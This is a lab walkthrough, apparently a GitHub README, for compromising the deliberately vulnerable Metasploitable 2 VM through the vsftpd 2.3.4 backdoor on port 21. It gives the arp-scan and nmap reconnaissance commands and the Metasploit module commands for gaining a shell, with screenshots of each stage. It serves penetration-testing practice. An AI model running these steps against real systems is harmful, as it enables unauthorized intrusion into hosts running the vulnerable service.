# Hack-Metasploitable-2-by-taking-advantage-of-vsftpd-port-21
Phase 1: Reconnaissance (Information Gathering)
1.	Identify the Target IP using ‘sudo arp-scan –localnet’
 <img width="940" height="522" alt="image" src="https://github.com/user-attachments/assets/8561b475-6695-4885-8d9a-d0708648559e" />

2.	Network Discovery: Use nmap to see which ports are open ‘nmap -sS -sV [Target_IP]’
 <img width="940" height="428" alt="image" src="https://github.com/user-attachments/assets/11dd2797-b6e5-420f-bff9-96e250368b33" />

Phase 2: Enumeration (Finding the "In")
1.	Aggressive Scanning: Run a more detailed scan to find OS information and run default scripts ‘nmap -A -p- [Target_IP]’
2.	Identifying a Target: which is vsftpd 2.3.4
<img width="940" height="490" alt="image" src="https://github.com/user-attachments/assets/4c92c550-b4c0-496d-97dc-d20759dbbe83" />

 
Phase 3: Exploitation (The Attack)
Exploiting the FTP Backdoor (Port 21)
1.	Launch Metasploit with ‘msfconsole’
 <img width="940" height="497" alt="image" src="https://github.com/user-attachments/assets/1a5b1fa9-d4ba-4a03-a68d-546d6f17a5e2" />

2.	Search and Select the Exploit 
‘search vsftpd’
 <img width="940" height="259" alt="image" src="https://github.com/user-attachments/assets/1f4f88e7-4dd7-41fd-b701-36b5fb5b7afb" />

‘use exploit/unix/ftp/vsftpd_234_backdoor’
<img width="940" height="233" alt="image" src="https://github.com/user-attachments/assets/edd53758-dc29-49d3-a161-135febcb5602" />

 
3.	Configure and Run:
‘set RHOSTS [Target_IP]’
‘exploit’
 <img width="940" height="287" alt="image" src="https://github.com/user-attachments/assets/37174945-b9a4-4871-9718-be7dccee12d0" />

Phase 4: Post-Exploitation
<img width="940" height="446" alt="image" src="https://github.com/user-attachments/assets/091f571c-bf62-4255-b911-c41cef891012" />
<img width="1090" height="520" alt="image" src="https://github.com/user-attachments/assets/437a3d69-001a-4b26-85e9-6c7c2f7ed8ce" />


 

